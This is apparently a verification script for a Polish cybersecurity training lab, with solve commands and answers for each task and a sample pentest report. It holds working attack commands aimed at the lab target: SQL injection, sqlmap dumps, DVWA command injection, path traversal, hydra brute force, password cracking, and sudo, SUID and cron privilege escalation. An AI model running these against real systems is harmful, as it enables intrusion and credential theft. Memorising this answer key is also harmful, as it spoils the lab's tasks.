'use strict';
// Checks on a live lab that every task can be solved. Usage: node test/verify-rooms.js (the lab must be running).
const { execFileSync } = require('child_process');
const { PATHS } = require('../lab/content');
const { Lab } = require('../lab/orchestrator');

const lab = new Lab();
const IP = lab.readSession().targetIp;
const SOC = lab.readSession().socIp;
const W = '/usr/share/wordlists/dirb/common.txt';
const U = `http://${IP}:8000`;
// The patch a learner makes in the shop copy on the target: a parameterised query, then a restart.
const LATA_PATCH = "sed -i -e 's|^        zapytanie = .*|        zapytanie = \"SELECT login FROM uzytkownicy WHERE login = ? AND haslo = ?\"|' -e 's|db.execute(zapytanie)|db.execute(zapytanie, (login, haslo))|' ~/sklep/sklep.py && sklep-start";
const soc = (cmd) => `ssh_soc ${JSON.stringify(cmd).replace(/\$/g, '\\$')}`;
const as = (user, cmd) => `ssh_as ${user} ${JSON.stringify(cmd).replace(/\$/g, '\\$')}`;
// A complete penetration test report: six findings, the most serious first, with masked passwords.
const PENTEST_REPORT = `# Raport z testu penetracyjnego: firma.lab

## Podsumowanie dla zarządu
Test wykazał, że osoba z zewnątrz może przejąć pełną kontrolę nad serwerem. Najpierw trzeba zmienić hasła i wyłączyć anonimowe usługi.

## Zakres i zasady
Serwer firma.lab w sieci laboratorium, wszystkie porty TCP, na zlecenie firmy Kowalski.

## Metodyka
Rozpoznanie nmapem, analiza usług, próby wykorzystania podatności, eskalacja uprawnień.

## Ustalenia

### Eskalacja uprawnień do roota przez sudo, SUID i cron
Poziom: krytyczny
Opis: konto stazysta może uruchomić find jako root, program koder ma bit SUID, a cron uruchamia zapisywalny skrypt.
Dowód: sudo -l pokazuje /usr/bin/find; find -exec daje powłokę roota.
Rekomendacja: usunąć wpis sudo, bit SUID i prawo zapisu do skryptu.

### Command injection w DVWA
Poziom: krytyczny
Opis: pole adresu IP przekazuje tekst do powłoki.
Dowód: wpisanie ; cat /var/www/flag.txt zwraca plik.
Rekomendacja: nie przekazywać danych użytkownika do powłoki.

### SQL injection w logowaniu
Poziom: wysoki
Opis: formularz /login skleja zapytanie SQL z danymi użytkownika.
Dowód: sqlmap wyciąga tabelę sekrety.
Rekomendacja: zapytania parametryzowane.

### Słabe hasła i hasła jawnym tekstem
Poziom: wysoki
Opis: hydra odgadła hasło anny (sun******), john złamał hasło marka. Notatka na FTP zawiera hasło SSH: Sta*********.
Dowód: hydra -l anna -P rockyou.txt ssh://cel
Rekomendacja: polityka haseł i blokada po nieudanych próbach.

### Path traversal i IDOR w panelu
Poziom: wysoki
Opis: parametr pliku przyjmuje ../, a profil innego użytkownika otwiera się po zmianie id. Ciasteczko z rolą da się podmienić.
Dowód: ?plik=../../etc/passwd
Rekomendacja: sprawdzać uprawnienia po stronie serwera.

### Anonimowy FTP i SMB bez hasła
Poziom: średni
Opis: logowanie anonymous na FTP działa (anonimowy dostęp), udział SMB publiczny nie wymaga hasła.
Dowód: ftp cel, użytkownik anonymous.
Rekomendacja: wyłączyć dostęp anonimowy.

## Rekomendacje
Najpierw eskalacja i command injection, potem hasła.
`;
const SOLVE = {
  'linux.kto': as('kursant', 'whoami'),
  'linux.ukryty': as('kursant', 'cat .ukryta_flaga'),
  'linux.grep': as('kursant', 'grep token logi/access.log'),
  'linux.linie': as('kursant', 'wc -l < logi/access.log'),
  'linux.find': as('kursant', "cat $(find . -name '*.key')"),
  'linux.chmod': as('kursant', 'chmod u+r dokumenty/zamkniety.txt && cat dokumenty/zamkniety.txt'),
  'siec.interfejs': "ip -4 -o addr | grep 192.168.104",
  'siec.ttl': `ping -c 1 ${IP}`,
  'siec.maska': 'echo $((2**8))',
  'siec.ssh': 'grep -w ^ssh /etc/services',
  'siec.nc': `echo key | nc -w 3 ${IP} 1337`,
  'ruch.port': `curl -sO ftp://${IP}/ruch.pcap; tcpdump -r ruch.pcap -nn 2>/dev/null`,
  'ruch.login': 'tcpdump -r ruch.pcap -A 2>/dev/null | grep -a login=',
  'ruch.haslo': 'tcpdump -r ruch.pcap -A 2>/dev/null | grep -a haslo=',
  'nmap.sn': 'nmap -h | grep -i "ping scan"',
  'nmap.ile': `nmap -p- ${IP} | grep -c "/tcp *open"`,
  'nmap.ftp': `nmap -sV -p21 ${IP}`,
  'nmap.wysoki': `nc -w 3 ${IP} 31337`,
  'ftp.user': `curl -sv ftp://${IP}/ 2>&1 | grep USER`,
  'ftp.flaga': `curl -s ftp://${IP}/flaga.txt`,
  'ftp.notatka': `curl -s ftp://${IP}/notatka_it.txt`,
  'smb.udzial': `smbclient -L //${IP} -N 2>&1`,
  'smb.grupa': `rpcclient -U "" -N ${IP} -c lsaquery`,
  'smb.flaga': `smbclient //${IP}/publiczny -N -c 'get flaga.txt -' 2>/dev/null`,
  'msf.szukaj': `msfconsole -q -x "help search; exit" 2>&1 | grep -i usage`,
  'msf.opcja': `msfconsole -q -x "use auxiliary/scanner/ftp/ftp_anonymous; show options; exit" 2>&1 | grep -A8 '^Module options'`,
  'msf.modul': `msfconsole -q -x "use auxiliary/scanner/ftp/ftp_anonymous; set RHOSTS ${IP}; run; info; exit" 2>&1 | grep -q 'Anonymous Read' && echo auxiliary/scanner/ftp/ftp_anonymous`,
  'http.server': `curl -sI ${U}/`,
  'http.zrodlo': `curl -s ${U}/`,
  'http.naglowek': `curl -sI ${U}/`,
  'enum.robots': `curl -s ${U}$(curl -s ${U}/robots.txt | awk '/Disallow/{print $2}')`,
  'enum.katalog': `gobuster dir -q -u ${U}/ -w ${W}`,
  'enum.haslo': `curl -s ${U}/backup/config.bak`,
  'sesje.cookie': `curl -s -b rola=admin ${U}/panel`,
  'sesje.idor': `curl -s '${U}/profil?id=0'`,
  'pliki.passwd': `curl -s '${U}/pliki?nazwa=../../../etc/passwd' | grep ^root`,
  'pliki.sekret': `curl -s '${U}/pliki?nazwa=../sekret.txt'`,
  'sqli.login': `curl -s --data-urlencode "login=' OR 1=1 -- " -d haslo=x ${U}/login`,
  'sqli.tabela': `sqlmap -u '${U}/produkt?id=1' --batch --flush-session --technique=BEU --tables`,
  'sqli.flaga': `sqlmap -u '${U}/produkt?id=1' --batch --technique=BEU --dump -T sekrety`,
  'lata-sqli.gdzie': as('kursant', 'grep -n SELECT ~/sklep/sklep.py'),
  'lata-sqli.atak': `curl -s --data-urlencode "login=' OR 1=1 -- " -d haslo=x http://${IP}:8001/login`,
  'lata-sqli.lata': `${as('kursant', LATA_PATCH)}; lata-testu ${IP}`,
  'lata-sqli.dlaczego': 'echo parametryzowane',
  'dvwa.admin': 'dvwa_login',
  'dvwa.flaga': `dvwa_login >/dev/null; curl -s -b /tmp/j --data-urlencode 'ip=127.0.0.1; cat /var/www/flag.txt' -d Submit=Submit http://${IP}/vulnerabilities/exec/`,
  'dvwa.gordon': `dvwa_login >/dev/null; curl -s -b /tmp/j -G http://${IP}/vulnerabilities/sqli/ --data-urlencode "id=1' UNION SELECT user, password FROM users -- " -d Submit=Submit | grep -oP "gordonb<br />Surname: \\K[0-9a-f]{32}" | head -1 | sed 's/^/gordonb:/' > g.txt; john --format=raw-md5 --wordlist=/usr/share/john/password.lst g.txt >/dev/null 2>&1; john --show --format=raw-md5 g.txt`,
  'krypto.b64': `curl -s ftp://${IP}/wiadomosc.b64 | base64 -d`,
  'krypto.md5': 'echo -n test | md5sum | cut -d" " -f1 | tr -d "\\n" | wc -c',
  'krypto.odwr': 'echo "hash: nie da sie zdekodowac"',
  'john.marek': `curl -sO ftp://${IP}/hash_marek.txt; curl -sO ftp://${IP}/hasla.txt; john --format=raw-md5 --wordlist=hasla.txt hash_marek.txt >/dev/null 2>&1; john --show --format=raw-md5 hash_marek.txt`,
  'hydra.haslo': `hydra -I -l anna -P hasla.txt -t 4 ssh://${IP} 2>/dev/null`,
  'hydra.raport': as('anna', 'cat raport.txt'),
  'sudo.co': as('stazysta', 'sudo -n -l'),
  'sudo.flaga': as('stazysta', 'sudo -n find /root -name flaga_sudo.txt -exec cat {} +'),
  'suid.ktory': as('stazysta', 'find / -perm -4000 -type f 2>/dev/null'),
  'suid.flaga': as('stazysta', 'koder /root/flaga_suid.txt | base64 -d'),
  'cron.skrypt': as('stazysta', 'cat /etc/cron.d/pa-kopie'),
  'cron.flaga': as('stazysta', "echo 'cp /root/flaga_cron.txt /tmp/f; chmod 644 /tmp/f' >> /opt/kopie/backup.sh; for i in $(seq 1 75); do [ -r /tmp/f ] && break; sleep 1; done; cat /tmp/f"),
  'linux-procesy.flaga': as('kursant', 'ps -eo user,args | grep [s]traznik'),
  'linux-procesy.kto': as('kursant', 'ps -eo user,args | grep [s]traznik'),
  'linux-procesy.usluga': as('kursant', 'systemctl list-units --type=service --no-pager | grep straznik'),
  'linux-procesy.opis': as('kursant', 'systemctl show -p Description pa-straznik'),
  'linux-procesy.sygnal': 'kill -l 15',
  'linux-procesy.zegar': as('kursant', 'pkill -USR1 -f [z]egar.py; sleep 1; cat /tmp/pa-zegar.txt'),
  'linux-bash.policz': as('kursant', 'bash bash/policz.sh'),
  'linux-bash.kod': as('kursant', 'bash/sprawdz.sh; echo kod=$?'),
  'linux-bash.zmienna': as('kursant', 'KLUCZ=otworz bash/sekret.sh'),
  'linux-bash.alarm': as('kursant', 'grep -l ALARM bash/dane/* | wc -l'),
  'linux-bash.suma': as('kursant', "awk '{s+=$1} END {print s}' bash/liczby.txt"),
  'dns.port': 'grep -w ^domain /etc/services',
  'dns.a': `host intranet.firma.lab ${IP}`,
  'dns.cname': `host www.firma.lab ${IP}`,
  'dns.mx': `host -t MX firma.lab ${IP}`,
  'dns.txt': `host -t TXT flaga.firma.lab ${IP}`,
  'tcp-udp.handshake': 'echo SYN-ACK',
  'tcp-udp.port': `sudo nmap -sU -p4030-4050 ${IP} | grep open`,
  'tcp-udp.flaga': `echo hej | nc -u -w 2 ${IP} 4040`,
  'tcp-udp.naglowek': 'echo 8',
  'przegladarka.kod': `curl -s -o /dev/null -w '%{http_code}' ${U}/metoda`,
  'przegladarka.metoda': `curl -s -X POST ${U}/metoda`,
  'przegladarka.przekierowanie': `curl -sI ${U}/stary-adres`,
  'przegladarka.jezyk': `curl -s -H 'Accept-Language: en' ${U}/jezyk`,
  'przegladarka.ciasteczko': `curl -sI ${U}/ciasteczko`,
  'tls.port': `nmap -p8400-8500 ${IP} | grep open`,
  'tls.wersja': `echo | openssl s_client -connect ${IP}:8443 2>&1 | grep -iE 'protocol|TLSv'`,
  'tls.cn': `echo | openssl s_client -connect ${IP}:8443 2>/dev/null | openssl x509 -noout -subject`,
  'tls.ou': `echo | openssl s_client -connect ${IP}:8443 2>/dev/null | openssl x509 -noout -subject`,
  'tls.samo': `c=$(echo | openssl s_client -connect ${IP}:8443 2>/dev/null); s=$(echo "$c" | openssl x509 -noout -subject | cut -d= -f2-); i=$(echo "$c" | openssl x509 -noout -issuer | cut -d= -f2-); [ "$s" = "$i" ] && echo tak`,
  'logi-linux.host': soc('head -1 sprawy/auth.log'),
  'logi-linux.nieudane': soc("grep 'Failed password' sprawy/auth.log | wc -l"),
  'logi-linux.ip': soc("grep 'Failed password' sprawy/auth.log | grep -oE 'from [0-9.]+' | sort | uniq -c | sort -n | tail -1"),
  'logi-linux.ile': soc("grep 'Failed password' sprawy/auth.log | grep -c 203.0.113.45"),
  'logi-linux.drugi': soc("grep 'Failed password for root' sprawy/auth.log | grep -oE 'from [0-9.]+' | sort | uniq -c"),
  'logi-linux.konto': soc("grep 'Accepted password' sprawy/auth.log | grep 203.0.113.45"),
  'logi-linux.czas': soc("grep 'Accepted password' sprawy/auth.log | grep 203.0.113.45"),
  'logi-linux.nowe': soc('grep useradd sprawy/auth.log'),
  'logi-www.linie': soc('wc -l < sprawy/access.log'),
  'logi-www.ip': soc("awk '{print $1}' sprawy/access.log | sort | uniq -c | sort -n | tail -1"),
  'logi-www.narzedzie': soc('grep 198.51.100.23 sprawy/access.log | head -1'),
  'logi-www.ile404': soc("grep gobuster sprawy/access.log | awk '{print $9}' | sort | uniq -c"),
  'logi-www.plik': soc("grep gobuster sprawy/access.log | grep '\" 200 '"),
  'logi-www.sqlmap': soc('grep -m1 UNION sprawy/access.log'),
  'logi-www.strona': soc('grep -m1 UNION sprawy/access.log'),
  'logi-centralne.port': soc('grep -h port /etc/rsyslog.d/*.conf'),
  'logi-centralne.katalog': soc('grep -h dynaFile -A0 /etc/rsyslog.d/*.conf; grep -h string= /etc/rsyslog.d/*.conf'),
  'logi-centralne.plik': soc('ls /var/log/zdalne/'),
  'logi-centralne.intruz': `${as('intruz', 'true')}; sleep 3; ${soc('grep intruz /var/log/zdalne/*target*.log')}`,
  'logi-centralne.sciezka': `curl -s -o /dev/null ${U}/szukam-sladu; sleep 3; ${soc('grep szukam-sladu /var/log/zdalne/*target*.log')}`,
  'poczta.program': `pa_talk 25 QUIT`,
  'poczta.vrfy': `pa_talk 25 'EHLO atak' 'VRFY zmyslony' QUIT`,
  'poczta.konto': `for u in szef biuro ksiegowosc; do echo "$u: $(pa_talk 25 'EHLO atak' "VRFY $u" QUIT | grep -E '^(252|550)')"; done | grep 252 | cut -d: -f1`,
  'poczta.temat': `pa_talk 110 'USER kursant' 'PASS kursant' 'TOP 2 0' QUIT | grep Subject`,
  'poczta.flaga': `pa_talk 110 'USER kursant' 'PASS kursant' 'TOP 1 0' QUIT | grep X-Flaga`,
  'poczta.odpowiedz': `pa_talk 25 'HELO atak' 'MAIL FROM:<kursant@firma.lab>' 'RCPT TO:<flagi@firma.lab>' DATA 'Subject: test' '' 'hej' . QUIT >/dev/null; n=$(pa_talk 110 'USER kursant' 'PASS kursant' STAT QUIT | grep -oP '^.OK \\K[0-9]+'); pa_talk 110 'USER kursant' 'PASS kursant' "RETR $n" QUIT`,
  'poczta.przekaz': `pa_talk 25 'HELO atak' 'MAIL FROM:<kursant@firma.lab>' 'RCPT TO:<ktos@example.com>' QUIT | grep -o '^554'`,
  'poczta.nadawca': 'echo nie',
  'poczta.ip': `pa_talk 110 'USER kursant' 'PASS kursant' 'TOP 3 0' QUIT | grep Received`,
  'poczta.domena': `pa_talk 110 'USER kursant' 'PASS kursant' 'TOP 3 0' QUIT | grep Return-Path`,
  'poczta.odpowiedz-do': `pa_talk 110 'USER kursant' 'PASS kursant' 'TOP 3 0' QUIT | grep Reply-To`,
  'os-czasu.host': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; cat k/web01/etc/hostname"),
  'os-czasu.pliki': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; find k -type f | wc -l"),
  'os-czasu.ile': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; find k -type f -newermt 2026-12-03 | wc -l"),
  'os-czasu.pierwszy': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; find k -type f -newermt 2026-12-03 -printf '%T+ %P\\n' | sort | head -1"),
  'os-czasu.ostatni': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; find k -type f -printf '%T+ %P\\n' | sort | tail -1"),
  'os-czasu.razem': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; a=$(stat -c %Y k/web01/home/backup/.ssh/authorized_keys); b=$(stat -c %Y k/web01/etc/passwd); echo $((b-a))"),
  'os-czasu.polecenie': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; grep useradd k/web01/home/backup/.bash_history"),
  'os-czasu.konto': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; find k -name .bash_history"),
  'slady.katalog': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; find k/web01/var/tmp k/web01/tmp -name '.*' 2>/dev/null | sed 's#k/web01##'"),
  'slady.skrypt': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; ls k/web01/var/tmp/.cache"),
  'slady.adres': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; grep -o 'http://[^/]*' k/web01/var/tmp/.cache/aktualizuj.sh"),
  'slady.cron': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; ls -lt k/web01/etc/cron.d | sed -n 2p"),
  'slady.minuty': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; cat k/web01/etc/cron.d/aktualizacja | cut -c3"),
  'slady.klucz': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; awk '{print $NF}' k/web01/home/backup/.ssh/authorized_keys"),
  'slady.pobrany': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; grep -E 'wget|rm ' k/web01/home/backup/.bash_history"),
  'slady.grupa': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; grep serwis2 k/web01/etc/group | cut -d: -f1 | head -1"),
  'slady.uid': soc("rm -rf k; mkdir k; tar xzf dowody/kopia-web01.tar.gz -C k; grep serwis2 k/web01/etc/passwd | cut -d: -f3"),
  'stego.typ': soc('file dowody/faktura.pdf'),
  'stego.bajty': soc('xxd -p -l4 dowody/faktura.pdf'),
  'stego.komentarz': soc('strings dowody/faktura.pdf | grep PA'),
  'stego.nazwa': soc('unzip -l dowody/faktura.pdf 2>/dev/null'),
  'stego.flaga': soc('unzip -p dowody/faktura.pdf tajne.txt 2>/dev/null | tail -1'),
  'pcap.pakiety': soc("tcpdump -r dowody/ruch-web01.pcap -nn 2>/dev/null | wc -l"),
  'pcap.zewnetrzny': soc("tcpdump -r dowody/ruch-web01.pcap -nn 2>/dev/null | grep -oE '[0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+' | grep -v '^10\\.' | sort -u"),
  'pcap.plik': soc("tcpdump -r dowody/ruch-web01.pcap -nn -A 'tcp port 80' 2>/dev/null | grep -ao 'GET [^ ]*' | sort -u"),
  'pcap.program': soc("tcpdump -r dowody/ruch-web01.pcap -nn -A 'tcp port 80' 2>/dev/null | grep -a User-Agent"),
  'pcap.rozmiar': soc("tcpdump -r dowody/ruch-web01.pcap -nn -A 'tcp port 80' 2>/dev/null | grep -a Content-Length"),
  'pcap.port': soc("tcpdump -r dowody/ruch-web01.pcap -nn host 203.0.113.45 2>/dev/null | grep -o '203.0.113.45\\.[0-9]*:' | sort | uniq -c | sort -n | tail -1"),
  'pcap.ile': soc("tcpdump -r dowody/ruch-web01.pcap -nn 'tcp port 8080' 2>/dev/null | grep -c 'HTTP: GET /zadanie'"),
  'pcap.minuty': soc("tcpdump -r dowody/ruch-web01.pcap -nn 'tcp port 8080 and tcp[13] == 2' 2>/dev/null | cut -c1-8; echo 5"),
  'pcap.dane': soc("tcpdump -r dowody/ruch-web01.pcap -nn -A 'tcp port 8080' 2>/dev/null | grep -a 'tar czf'"),
  'dns-ruch.zapytania': soc("tcpdump -r dowody/ruch-web01.pcap -nn port 53 2>/dev/null | grep -c ' A? '"),
  'dns-ruch.domena': soc("tcpdump -r dowody/ruch-web01.pcap -nn port 53 2>/dev/null | grep -o 'A? [^ ]*' | awk -F. '{print $(NF-2)\".\"$(NF-1)}' | sort | uniq -c"),
  'dns-ruch.ile': soc("tcpdump -r dowody/ruch-web01.pcap -nn port 53 2>/dev/null | grep -c 'A? .*kowalski-wsparcie'"),
  'dns-ruch.odpowiedz': soc("tcpdump -r dowody/ruch-web01.pcap -nn port 53 2>/dev/null | grep -o NXDomain | sort -u"),
  'dns-ruch.kodowanie': 'echo hex',
  'dns-ruch.flaga': soc("tcpdump -r dowody/ruch-web01.pcap -nn port 53 2>/dev/null | grep -o 'A? [0-9a-f]*\\.kowalski' | cut -d' ' -f2 | cut -d. -f1 | tr -d '\\n' | xxd -r -p"),
  'dns-ruch.rekordy': soc("tcpdump -r dowody/ruch-web01.pcap -nn port 53 2>/dev/null | grep -o 'A? [0-9a-f]*\\.kowalski' | cut -d' ' -f2 | cut -d. -f1 | tr -d '\\n' | xxd -r -p"),
  'incydent.odciecie': 'echo powstrzymanie',
  'incydent.usuniecie': 'echo usunięcie',
  'incydent.kopia': 'echo odzyskiwanie',
  'incydent.wnioski': 'echo wnioski',
  'incydent.flaga': soc("printf '203.0.113.45\\nkowalski-wsparcie.example\\nserwis2\\n/var/tmp/.cache/aktualizuj.sh\\n/etc/cron.d/aktualizacja\\nkali@atak\\n' > /tmp/ioc.txt; ioc /tmp/ioc.txt"),
  'incydent.klucz': 'echo authorized_keys',
  'incydent.konto': 'echo serwis2',
  'incydent.zapora': 'echo 203.0.113.45',
  'incydent.wyciek': 'echo klienci.csv',
  'raport.zgoda': 'echo pisemnej zgody',
  'raport.zakres': 'echo zakres',
  'raport.wplyw': 'echo wpływu',
  'raport.cvss': 'echo CVSS',
  'raport.najwyzszy': 'echo krytyczny',
  'raport.dowod': 'echo dowód',
  'raport.maska': 'echo maskuję',
  'raport.flaga': `test -s ~/raport/szablon.md && raport-testu ~/raport/szablon.md | head -1; echo ${Buffer.from(PENTEST_REPORT).toString('base64')} | base64 -d > /tmp/rt.md; raport-testu /tmp/rt.md`,
  'raport-incydent.odbiorca': 'echo zarząd',
  'raport-incydent.data': soc("grep 'Accepted password' sprawy/auth.log | grep 203.0.113.45; echo 2026-12-03"),
  'raport-incydent.flaga': soc("cp raport/szablon.md /tmp/r.md; sed -i 's/^<!--.*-->$//' /tmp/r.md; sed -i '/^## Podsumowanie/a 2026-12-03 atakujacy z 203.0.113.45 zgadl haslo konta backup, zalozyl serwis2, cron i klucz w authorized_keys, wyniosl klienci.csv przez DNS.' /tmp/r.md; for h in 'Oś czasu' 'Wskaźniki' 'Wpływ' 'Działania' 'Rekomendacje'; do sed -i \"/^## $h/a tresc\" /tmp/r.md; done; raport /tmp/r.md"),
  'raport-incydent.przyczyna': 'echo słabe hasło',
  'raport-incydent.ssh': 'echo kluczem',
  'raport-incydent.monitoring': 'echo reguła wykrywania',
  'logi-centralne.hydra': `${as('anna', 'true')}; sleep 3; ${soc("grep 'Accepted' /var/log/zdalne/*target*.log | grep anna")}`,
  'wykryj-skan.adres': soc("grep -oE 'SRC=[^ ]+ .*DPT=[0-9]+' sprawy/zapora.log | awk '{print $1, $NF}' | sort -u | awk '{print $1}' | uniq -c | sort -n | tail -1"),
  'wykryj-skan.porty': soc("grep 'SRC=198.51.100.66 ' sprawy/zapora.log | grep -o 'DPT=[0-9]*' | sort -u | wc -l"),
  'wykryj-skan.otwarte': soc("grep 'SRC=198.51.100.66 ' sprawy/zapora.log | grep -c ACCEPT"),
  'wykryj-skan.wolny': soc("grep -oE 'SRC=[^ ]+ .*DPT=[0-9]+' sprawy/zapora.log | awk '{print $1, $NF}' | sort -u | awk '{print $1}' | uniq -c | sort -n | tail -2 | head -1"),
  'wykryj-skan.wolne-porty': soc("grep 'SRC=192.0.2.200 ' sprawy/zapora.log | grep -o 'DPT=[0-9]*' | sort -u | wc -l"),
  'wykryj-skan.minuty': soc("grep 'SRC=192.0.2.200 ' sprawy/zapora.log | head -3 | awk '{print $3}'; echo 30"),
  'wykryj-skan.klient': soc("grep -o 'SRC=[^ ]*' sprawy/zapora.log | sort | uniq -c | sort -n | tail -2 | head -1"),
  'wykryj-skan.nazwa': `nmap -sV -p22,8000 ${IP} >/dev/null 2>&1; sleep 5; ${soc("grep -o 'GET /nmap[a-z]*' /var/log/zdalne/*target*.log | tail -1")}`,
  'wykryj-skan.plik': soc("grep -o 'GET /nice[^ ]*' /var/log/zdalne/*target*.log | tail -1 | python3 -c 'import sys,urllib.parse;print(urllib.parse.unquote(sys.stdin.read()))'"),
  'wykryj-skan.kod': soc("grep -a 'Bad request' /var/log/zdalne/*target*.log | tail -1 | grep -o 'code [0-9]*'"),
  'wykryj-hasla.nieudane': soc("grep -c 'Failed password' sprawy/poczta-auth.log"),
  'wykryj-hasla.adresy': soc("grep 'Failed password' sprawy/poczta-auth.log | grep -o 'from 203.0.113.[0-9]*' | sort -u | wc -l"),
  'wykryj-hasla.konta': soc("grep 'Failed password' sprawy/poczta-auth.log | grep 'from 203.0.113' | grep -o 'for [a-z]*' | sort -u | wc -l"),
  'wykryj-hasla.razy': soc("grep 'Failed password' sprawy/poczta-auth.log | grep 'from 203.0.113' | grep -o 'for [a-z]*' | sort | uniq -c | sort -n | tail -1"),
  'wykryj-hasla.typ': 'echo password spraying',
  'wykryj-hasla.pracownik': soc("grep 'Failed password' sprawy/poczta-auth.log | grep -o 'from 10[.0-9]*' | sort | uniq -c | sort -n | tail -1"),
  'wykryj-hasla.jego-konto': soc("grep 'Failed password.*from 10.0.0.31' sprawy/poczta-auth.log | grep -o 'for [a-z]*' | sort -u"),
  'wykryj-hasla.przejete': soc("grep 'Accepted password.*from 203.0.113' sprawy/poczta-auth.log"),
  'wykryj-hasla.skad': soc("grep 'Accepted password.*from 203.0.113' sprawy/poczta-auth.log"),
  'wykryj-hasla.czas': soc("grep 'Accepted password.*from 203.0.113' sprawy/poczta-auth.log"),
  'reguly.zero': soc('regula reguly/przyklad.reg'),
  'reguly.flaga1': soc("sed 's/^prog:.*/prog: 10/' reguly/przyklad.reg > /tmp/r1.reg; regula /tmp/r1.reg"),
  'reguly.falszywy': soc("printf 'plik: sprawy/zapora.log\\ngrupuj: SRC=\\nprog: 41\\n' > /tmp/r2.reg; regula /tmp/r2.reg"),
  'reguly.flaga2': soc("printf 'plik: sprawy/zapora.log\\ngrupuj: SRC=\\nlicz: DPT=\\nprog: 10\\n' > /tmp/r3.reg; regula /tmp/r3.reg"),
  'reguly.flaga3': soc("printf 'plik: sprawy/poczta-auth.log\\nszukaj: Failed password\\ngrupuj: from\\nlicz: for\\nprog: 5\\n' > /tmp/r4.reg; regula /tmp/r4.reg"),
};
const PASS = { intruz: 'zle-haslo', kursant: 'kursant', anna: 'sunshine', stazysta: 'Stazysta2026' };
const prelude = `
export PATH="$PATH:/usr/sbin"
cd "$(mktemp -d)"
ssh_as() {
  printf '#!/bin/sh\\necho "$PA_PASS"\\n' > ask; chmod +x ask
  case $1 in ${Object.entries(PASS).map(([u, p]) => `${u}) P='${p}';;`).join(' ')} esac
  PA_PASS=$P SSH_ASKPASS=$PWD/ask SSH_ASKPASS_REQUIRE=force ssh -q -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null $1@${IP} "$2" </dev/null
}
ssh_soc() {
  printf '#!/bin/sh\necho analityk\n' > asks; chmod +x asks
  SSH_ASKPASS=$PWD/asks SSH_ASKPASS_REQUIRE=force ssh -q -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null analityk@${SOC} "$1" </dev/null
}
pa_talk() {
  local port=$1; shift
  { sleep 1; for l in "$@"; do printf '%s\r\n' "$l"; sleep 0.4; done; sleep 1; } | nc -w 3 ${IP} $port
}
dvwa_login() {
  rm -f /tmp/j; t=$(curl -s -c /tmp/j http://${IP}/login.php | grep -oP "user_token. value=.\\K[0-9a-f]+")
  curl -s -c /tmp/j -b /tmp/j -o /dev/null -w 'haslo=password %{redirect_url}\\n' -d "username=admin&password=password&Login=Login&user_token=$t" http://${IP}/login.php
  sed -i 's/impossible$/low/' /tmp/j
}
`;
const tasks = PATHS.flatMap((p) => p.rooms.flatMap((r) => r.tasks));
const only = process.argv[2];
const script = prelude + tasks.filter((t) => !only || t.id.startsWith(only))
  .map((t) => `printf '\\n@@${t.id}\\n'\n( ${SOLVE[t.id] || 'echo NO_SOLUTION'} ) 2>&1 </dev/null`).join('\n') + '\ntrue\n';
const out = execFileSync(lab.limaBin(), ['shell', '--workdir', '/', 'pa-lab-attacker', 'bash', '-l', '-s'], { input: script, maxBuffer: 1 << 26 }).toString();
const results = Object.fromEntries(out.split(/^@@/m).slice(1).map((b) => [b.slice(0, b.indexOf('\n')), b.slice(b.indexOf('\n') + 1)]));
let bad = 0;
const expected = tasks.filter((t) => !only || t.id.startsWith(only));
for (const t of expected) if (!(t.id in results)) { bad++; console.log(`✗ ${t.id} (no result)`); }
for (const t of tasks) {
  if (!(t.id in results)) continue;
  const ok = t.answers.some((a) => results[t.id].toLowerCase().includes(a.trim().toLowerCase()));
  if (!ok) { bad++; console.log(`✗ ${t.id} (expected ${t.answers[0]})\n${results[t.id].slice(-600)}`); }
}
console.log(`${expected.length - bad}/${expected.length} tasks can be solved`);
process.exit(bad ? 1 : 0);
